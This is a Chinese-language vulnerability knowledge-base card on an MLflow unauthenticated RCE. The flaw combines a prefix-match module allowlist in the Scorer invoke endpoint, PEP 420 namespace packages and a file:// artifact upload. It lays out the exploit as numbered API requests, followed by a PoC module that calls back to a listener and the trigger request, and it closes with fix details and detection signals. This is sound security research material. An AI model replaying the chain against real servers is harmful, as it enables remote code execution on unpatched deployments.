---
id: web-python-deserialization-mlflow-third-party-scorer-import-module-prefix-pep420-rce
title: MLflow 第三方 Scorer 反序列化：/ajax-api/3.0/mlflow/scorer/invoke 在主进程同步 model_validate_json，third_party_scorer_data.module 走 startswith 包前缀白名单 + PEP 420 隐式命名空间包，importlib.import_module 执行注入 .py 的顶层代码（CVE-2026-116692）
type: scenario
domain: web
path: web/python/deserialization
technique: mlflow-third-party-scorer-import-module-prefix-pep420-rce
tags:
- python
- deserialization
- mlflow
- importlib
- pep420
- namespace-package
- allowlist-bypass
- rce
- ai-ml-platform
- cve-2026-116692
cve:
- CVE-2026-116692
severity: critical
confidence: high
status: verified
created: '2026-12-25'
updated: '2026-12-25'
affected_versions: 'MLflow 3.12.0rc0 至 < 3.17.0（v3.17.0 / PR #25906 修复，commit a732443e695c3c677680c54320efc394c81654ab）'
verification:
  verified_by: verifier-V1549
  verified_at: '2026-12-25T19:29:04+08:00'
  notes: '已对照原文与图 18/19/24/26 核对：CVE-2026-116692、GHSA-26p8-2jq9-3vq9、影响范围 3.12.0rc0 至 < 3.17.0、修复 PR #25906/commit a732443e、机制、步骤与实测输出一致；上游 v3.17.0 仍允许 file:// artifact_location 已在 affected_versions 注明。'
url: /docs/web/python/deserialization/web-python-deserialization-mlflow-third-party-scorer-import-module-prefix-pep420-rce/
draft: false
kb_aliases:
- CVE-2026-116692
- GHSA-26p8-2jq9-3vq9
- MLflow 第三方 Scorer 反序列化
- scorer/invoke 反序列化 RCE
- third_party_scorer_data import_module
- THIRD_PARTY_SCORER_ALLOWED_MODULES 前缀绕过
- PEP 420 隐式命名空间包 import
- mlflow.genai.scorers.ragas 目录写入
- Scorer.model_validate_json
- metric_name 二次导入
---

## 一句话结论

MLflow 3.12.0 起第三方 Scorer 的序列化字段 `third_party_scorer_data` 中 `module` 可由调用方控制；`POST /ajax-api/3.0/mlflow/scorer/invoke`（`_invoke_scorer_handler`）虽名为异步，却在 `submit_job` 之前就在 Tracking Server 主进程同步执行 `Scorer.model_validate_json(serialized_scorer)`；`base.py` 的白名单是包前缀匹配 `module_path == m or module_path.startswith(m + ".")`，配合 Python 3 的 PEP 420 隐式命名空间包（目录无 `__init__.py` 也能 import），只要把一个 `.py` 放进四个允许包（`ragas`/`deepeval`/`trulens`/`phoenix`，随 mlflow 装在 site/dist-packages）下的任意子目录，`importlib.import_module(module_path)` 就会加载它并执行模块顶层代码 → 未认证 RCE（CWE-470/CWE-94，Critical）。原文用 `artifact_location: file://<...>/mlflow/genai/scorers/ragas` + `upload-artifact` 把 `oob_poc.py` 写进包目录，v3.16.0 触发 OOB 回连，v3.17.0 在导入前被精确白名单拦截。

## 原理

- **序列化字段与入口**：MLflow 自 3.12.0 支持第三方评估框架（`ragas`/`deepeval`/`trulens`/`phoenix`）Scorer 的序列化与远程调用；序列化 JSON 形如 `{"name":"oob_poc","mlflow_version":"3.16.0","serialization_version":1,"third_party_scorer_data":{"module":"...","class":"OobScorer","metric_name":"probe","kwargs":{}}}`。HTTP 入口 `POST /ajax-api/3.0/mlflow/scorer/invoke` → `_invoke_scorer_handler`（`handlers.py:7278-7338`）。
- **主进程同步反序列化**：handler 注释写 "asynchronously"、设计上是 `submit_job` 丢进后台队列，但源码第 7338 行在 `submit_job` 之前就执行 `scorer = Scorer.model_validate_json(serialized_scorer)`——这段在 Tracking Server 主进程里同步运行。前置的 `_validate_serialized_scorer_payload(serialized_scorer)`（`handlers.py:5842-5862`）主要拦自定义源码字段 `call_source` 及会劫持外联的 `kwargs`，对带 `third_party_scorer_data` 的请求直接放行进入反序列化。
- **白名单是包前缀而非精确模块**：修复前 `mlflow/genai/scorers/scorer_utils.py:44-51` 的 `THIRD_PARTY_SCORER_ALLOWED_MODULES` 是 4 个顶层包 `mlflow.genai.scorers.{ragas,deepeval,trulens,phoenix}`，`base.py:574-582` 的检查是 `if not any(module_path == m or module_path.startswith(m + ".") for m in THIRD_PARTY_SCORER_ALLOWED_MODULES): raise`，于是这 4 个包下任意多级子模块都被允许。
- **PEP 420 隐式命名空间包让任意子目录可导入**：Python 3 对没有 `__init__.py` 的目录按命名空间包处理；四个包目录随 mlflow 主包装进 site-packages（容器内 `dist-packages`），不依赖用户是否安装 `ragas` 等库。包目录下只要多出 `<子目录>/<x>.py`，`module_path = mlflow.genai.scorers.<pkg>.<子目录>.<x>` 就能通过前缀检查，并在 `importlib.import_module(module_path)`（`base.py:593`）加载时执行模块顶层代码；即使后续 `getattr(module, class_name)` 找不到类，代码也已经执行。
- **实例化前不校验类型**：`base.py:599-624` 中 `scorer_class = getattr(module, class_name, None)` 之后没有 `issubclass(..., Scorer)` 校验，直接 `scorer_class(**init_kwargs)`；顶层代码在 import 阶段就执行，类 `__init__` 还能被进一步调用。
- **文件放置（上游原语）**：见 [[web-python-mlflow-artifact-location-file-scheme-arbitrary-dir-write]]：`create_experiment` 接受 `artifact_location: file:///usr/local/lib/python3.12/dist-packages/mlflow/genai/scorers/ragas`；`runs/create` 派生 `<run_id>/artifacts` 并由 `LocalArtifactRepository` 自动 `mkdir`；`upload-artifact?run_uuid=<run_id>&path=oob_poc.py` 把文件写进该目录（其上载校验只保证不跳出 `artifact_uri` 根）。
- **实测**：v3.16.0 上 `oob_poc.py` 顶层 `urllib.request.urlopen("http://127.0.0.1:8888/CVE-2026-116692-PROOF-"+os.urandom(8).hex())` 被导入执行 → 监听日志 `OOB GET /CVE-2026-116692-PROOF-da7f718e486633e5 from=127.0.0.1 UA=Python-urllib/3.12`；HTTP 响应 400 `class 'OobScorer' not found in module '...oob_poc'`（已越过 `import_module` 进入 `getattr`）。同一请求打 v3.17.0 → 400 `module '...oob_poc' is not in the allow-list [...]`，监听无新日志。
- **默认部署前提**：`mlflow server` 默认 `--app-name` 为 `None`（不认证）；官方镜像 `docker/Dockerfile:1-3` 未声明 `USER`（默认 uid 0，EUID 0），四个 scorer 包目录 `writable=True`；`--user 1000:1000` 后 `writable=False`，该链即无法落盘。
- **修复（v3.17.0 / PR #25906 / commit a732443e）四层**：① `scorer_utils.py` 把 4 个前缀换成精确 13 个定义 Scorer 的模块白名单（`ragas.scorers`、`ragas.scorers.agentic_metrics`、`ragas.scorers.comparison_metrics`、`ragas.scorers.rag_metrics`、`deepeval.scorers*` 5 项、`trulens.scorers.agent_trace` 等）；② `base.py` 改为精确集合判断 `if module_path not in THIRD_PARTY_SCORER_ALLOWED_MODULES`；③ 增加 `metric_name.isidentifier()` 与拒绝 `kwargs` 里的 `metric_name`；④ 增加 `inspect.isclass(scorer_class) and issubclass(scorer_class, Scorer)` 校验。
- **其余两条源码级旁路（原文只做源码分析，未单独给 OOB 实证）**：① `metric_name` 二次拼接导入路径：`ragas/registry.py:155-159` 的 `_get_config` 对未知 metric 返回 `MetricConfig(f"ragas.metrics.collections.{metric_name}")`，随后 `get_metric_class`（117-120）按最后一个点号切分模块与类名并 `__import__`；`deepeval/registry.py:67-73` 有同款 `deepeval.metrics` 回退逻辑，带点号的 `metric_name` 可把导入引到子目录。② `kwargs["metric_name"]` 覆盖：`base.py:605-612` 在子类用 `ClassVar` 固定 `metric_name` 时跳过设置 `init_kwargs["metric_name"]`，却没剔除调用方在 `data["kwargs"]` 里夹带的 `"metric_name"`，透传进注册表查找绕过顶层校验。
- **影响与边界**：未认证远程在主进程执行任意 Python 顶层代码（RCE）；`class` 名不存在也不影响 import 阶段执行；成立依赖服务端进程能往四个 scorer 包目录之一写文件（默认 root 镜像可写；非 root 只读包目录则不能）。

## 触发条件

- 目标为 MLflow 3.12.0rc0 至 < 3.17.0；`mlflow server` 默认不认证（`--app-name` 为 None），或攻击者具备调用 `/ajax-api/3.0/mlflow/scorer/invoke` 的权限。
- 服务端进程能向 `mlflow.genai.scorers.{ragas,deepeval,trulens,phoenix}` 任一包目录写文件（默认 root 容器可写；可经 `artifact_location: file://` + `upload-artifact` 写入，见关联卡）。
- 攻击者能把 `.py` 放进上述包目录的子目录（PEP 420 隐式命名空间包，无需 `__init__.py`），且拼出的模块路径匹配前缀白名单 `startswith(m + ".")`；`<run_id>` 等目录段能作为模块段（uuid hex，字母开头更稳妥）。
- 目标上存在 `mlflow.genai.scorers.*` 目录（随 mlflow 安装）；请求的 `trace_ids`/`experiment_id` 能通过前置校验。

## 利用步骤

1. 确认容器内包目录：`docker exec <c> python3 -c "import mlflow.genai.scorers.ragas as r; print(r.__path__[0])"` → `/usr/local/lib/python3.12/dist-packages/mlflow/genai/scorers/ragas`。
2. `POST /api/2.0/mlflow/experiments/create`：`{"name":"exp-oob-poc","artifact_location":"file:///usr/local/lib/python3.12/dist-packages/mlflow/genai/scorers/ragas"}` → `experiment_id`（如 `"3"`）。
3. `POST /api/2.0/mlflow/runs/create`：`{"experiment_id":"3","run_id":"c0000000000000000000000000000001"}` → 响应 `run_id`（如 `f878e2016b3f436fb96e45d6f960e528`）、`artifact_uri` = `.../ragas/<run_id>/artifacts`。
4. `POST /ajax-api/2.0/mlflow/upload-artifact?run_uuid=<run_id>&path=oob_poc.py`（`Content-Type: application/octet-stream`，body 为模块内容）；容器内 `ls` 确认落到 `.../ragas/<run_id>/artifacts/oob_poc.py`。
5. `POST /ajax-api/3.0/mlflow/scorer/invoke`，`serialized_scorer` 里 `third_party_scorer_data.module = "mlflow.genai.scorers.ragas.<run_id>.artifacts.oob_poc"`、`class = "OobScorer"`、`metric_name = "probe"`、`kwargs = {}`。
6. 观察：v3.16.0 → OOB 监听收到带随机 token 的 GET、HTTP 400 `class 'OobScorer' not found ...`；v3.17.0 → 400 `module '...' is not in the allow-list [...]`、无回连。

## PoC

`oob_poc.py`（顶层代码在 import 阶段执行，仅向本机监听端口发一条带随机 token 的 GET）：

```python
import os, urllib.request

TOKEN = "CVE-2026-116692-PROOF-" + os.urandom(8).hex()
OOB_URL = "http://127.0.0.1:8888/" + TOKEN        # 宿主机跑 MLflow
# OOB_URL = "http://host.docker.internal:8888/" + TOKEN   # Docker 容器跑 MLflow
try:
    urllib.request.urlopen(OOB_URL, timeout=2)
except Exception:
    pass
```

触发请求：

```http
POST /ajax-api/3.0/mlflow/scorer/invoke HTTP/1.1
Host: 127.0.0.1:15000
Content-Type: application/json

{
  "experiment_id": "3",
  "trace_ids": ["tr-00000000000000000000000000000000"],
  "serialized_scorer": "{\"name\":\"oob_poc\",\"mlflow_version\":\"3.16.0\",\"serialization_version\":1,\"third_party_scorer_data\":{\"module\":\"mlflow.genai.scorers.ragas.<run_id>.artifacts.oob_poc\",\"class\":\"OobScorer\",\"metric_name\":\"probe\",\"kwargs\":{}}}"
}
```

v3.16.0 OOB 监听日志：`OOB GET /CVE-2026-116692-PROOF-da7f718e486633e5  from=127.0.0.1  UA=Python-urllib/3.12`。

## 变体与关联

- **上游原语**：[[web-python-mlflow-artifact-location-file-scheme-arbitrary-dir-write]]（`artifact_location: file://` 任意目录 + `upload-artifact` 写包目录）。
- **同类「写入 Python 模块 + 服务端 import」RCE**：[[web-python-upload-overwrite-dynamic-import-module-rce]]（上传覆盖请求期 import 的本地模块）、[[web-python-upload-traversal-pth-sitepackages-rce]]（穿越写 `.pth` 启动执行）；都是「可写模块路径 + import 即执行」的不同入口，本卡入口是 MLflow 的 Scorer 反序列化字段。
- **同族导入/白名单绕过**：`web-python-deserialization-restricted-unpickler-import-hijack-module-getattribute` 等 restricted unpickler 系列（白名单对象/绕过点不同）；[[ai-security-supply-chain-keras-config-dynamic-class-rce]]（Keras `.keras` 的 `config.module`/`class_name` 直接交给 `importlib.import_module`，`class_name == "function"` 再调任意函数，CVE-2025-1550）——同为「不可信配置字段控 module → import_module → RCE」，本卡多了包前缀白名单被 PEP 420 隐式命名空间包绕过与 `artifact_location: file://` 放置步骤。
- **修复后的源码级旁路**：`metric_name` 二次拼接（`ragas.metrics.collections.{metric_name}` / `deepeval.metrics`）与 `kwargs["metric_name"]` 覆盖，PR #25906 用 `metric_name.isidentifier()` + 拒绝 `kwargs` 内 `metric_name` 收口。
- **同版本相关提交（原文表列，未给 PoC）**：#25890 拒绝可篡改外联的 kwargs（GHSA-2wqp-q3c6-ccj5）；#26225 自定义装饰器 Scorer（`call_source`）限制仅在 Job Executor 子进程（校验 `_MLFLOW_IN_JOB_EXECUTOR` 与 `_MLFLOW_SERVER_BOOT_ID`）；#26157 Basic Auth 下 Run/Trace/ModelVersion 等子资源权限；#26428 paddle flavor `MLFLOW_ALLOW_PICKLE_DESERIALIZATION` 显式开关。

## 检测与防御

- **修复**：升级 MLflow >= v3.17.0（PR #25906）：`THIRD_PARTY_SCORER_ALLOWED_MODULES` 从前缀匹配改为精确 13 模块集合；`metric_name.isidentifier()`；拒绝 `kwargs["metric_name"]`；`inspect.isclass` + `issubclass(Scorer)` 校验。
- **防漂移**：官方在 `tests/genai/scorers/test_serialization.py` 增加 `test_third_party_scorer_allow_list_is_exactly_the_scorer_defining_modules`，用 `ast` 扫描四个框架包里所有定义 `*Scorer` 子类的模块，断言集合与 `THIRD_PARTY_SCORER_ALLOWED_MODULES` 完全相等（既防漏配也防混入不定义 Scorer 的中间包）；新增测试回放到父提交 `a732443e695c~1` 多条 `FAILED`，修复提交全部 `PASSED`。
- **部署加固**：非 root 运行（`--user 1000:1000`、K8s `readOnlyRootFilesystem: true`）+ scorer 包目录只读 + 对象存储（`--serve-artifacts --artifacts-destination s3://...`）+ 开启 `--app-name basic-auth` / `--allowed-hosts` + 保持 `MLFLOW_SERVER_ENABLE_CUSTOM_SCORERS=false`；基线自检脚本见 [[defense-hardening-mlflow-scorer-deserialization-baseline-posture-check]]。
- **检测信号**：`/ajax-api/3.0/mlflow/scorer/invoke` 的 `third_party_scorer_data.module` 含非标准子目录段（`<uuid>/artifacts.<name>`）；`mlflow.genai.scorers.*` 包目录下出现新的 `<run_id>/artifacts/*.py`；Experiment `artifact_location` 指向 `dist-packages`/`site-packages`；Scorer 响应出现 `class '...' not found in module '...'` 或 `is not in the allow-list [...]`；非预期模块被导入（可结合 import 审计/进程日志）。
